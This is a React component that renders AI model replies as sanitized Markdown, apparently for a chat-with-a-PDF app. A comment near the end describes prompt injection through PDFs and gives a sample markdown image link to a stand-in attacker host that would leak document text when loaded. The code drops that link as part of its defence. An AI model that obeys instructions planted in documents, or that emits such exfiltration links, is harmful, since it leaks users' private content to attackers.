"use client";
import type { ComponentProps, ElementType } from "react";
import Markdown, { type Components } from "react-markdown";
import remarkGfm from "remark-gfm";

// Renders Tag with fixed classes, dropping the hast `node` prop react-markdown passes in.
function styled<T extends ElementType>(Tag: T, className: string) {
  const Element = Tag as ElementType;
  function Styled({ node, ...props }: ComponentProps<T> & { node?: unknown }) {
    void node;
    return <Element className={className} {...props} />;
  }
  return Styled;
}

const components: Components = {
  p: styled("p", "mb-2 last:mb-0"),
  ul: styled("ul", "mb-2 list-disc space-y-1 pl-5 last:mb-0"),
  ol: styled("ol", "mb-2 list-decimal space-y-1 pl-5 last:mb-0"),
  h1: styled("h3", "mb-2 mt-3 text-base font-semibold first:mt-0"),
  h2: styled("h3", "mb-2 mt-3 text-base font-semibold first:mt-0"),
  h3: styled("h4", "mb-1 mt-3 font-semibold first:mt-0"),
  a: ({ node, ...props }) => {
    void node;
    return <a className="text-indigo-600 underline underline-offset-2" target="_blank" rel="noopener noreferrer nofollow" {...props} />;
  },
  blockquote: styled("blockquote", "mb-2 border-l-2 border-slate-300 pl-3 text-slate-600"),
  code: styled("code", "rounded bg-slate-200 px-1 py-0.5 font-mono text-[0.85em]"),
  pre: styled("pre", "mb-2 overflow-x-auto rounded bg-slate-900 p-3 text-slate-100 [&_code]:bg-transparent [&_code]:p-0"),
  table: ({ node, ...props }) => {
    void node;
    return (
      <div className="mb-2 overflow-x-auto">
        <table className="w-full border-collapse text-left text-xs" {...props} />
      </div>
    );
  },
  th: styled("th", "border border-slate-300 bg-slate-100 px-2 py-1 font-semibold"),
  td: styled("td", "border border-slate-300 px-2 py-1 align-top"),
};

// Model output is untrusted: a PDF can carry instructions that steer the answer. Raw HTML is
// dropped, URLs go through react-markdown's safe default (no javascript:), and images are not
// rendered at all, since ![](https://attacker/?q=<document text>) would leak data on load.
export default function MarkdownMessage({ content }: { content: string }) {
  return (
    <div className="text-sm leading-relaxed break-words">
      <Markdown remarkPlugins={[remarkGfm]} components={components} skipHtml disallowedElements={["img"]}>
        {content}
      </Markdown>
    </div>
  );
}
